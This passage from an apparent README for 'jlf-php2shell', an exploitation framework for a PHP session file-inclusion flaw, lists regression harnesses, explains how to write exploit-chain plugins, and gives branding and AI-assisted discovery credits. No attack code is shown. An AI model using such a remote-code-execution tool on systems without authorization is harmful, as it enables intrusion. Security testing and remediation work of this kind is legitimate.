  verify_session_lfi.py classic session-lfi regression harness
  cross_sapi_verify.py cross-SAPI session-lfi regression harness
examples/session_test_fixtures/  minimal PHP test pages for session-lfi regression only
```

### 15.2 Plugin development
See `docs/PLUGIN_DEV.md` and `chains/base.py`. Custom chains subclass `BaseChain`, set `name` and `required_action`, implement `_execute_impl(context, **kwargs) -> ChainResult`, and must never set `rce_confirmed=True` without real verified proof.

### 15.3 Branding and slogan
- Author / brand: **Jake / jakelo.ai**, MIT license.
- Slogan: `AI Found It. AI Proves It. AI Helps Close It.` with subtitle `From AI-assisted discovery to verified proof and client-ready remediation.`
- Slogan rationale and non-affiliation: PHP2Shell discovery was AI-assisted (Wiz Atlas / Gemini 4 Argon / GPT-5.6 Sol and OpenAI GPT-5.6 Sol under Patch the Planet, per public Oct 21, 2026 write-ups from Wiz, OpenAI, and the PHP Foundation). `jlf-php2shell` closes the loop with verified exploitation, honest cleanup accounting, and client remediation. Full credits, non-affiliation statement, and clean-room provenance note are in `NOTICE`.
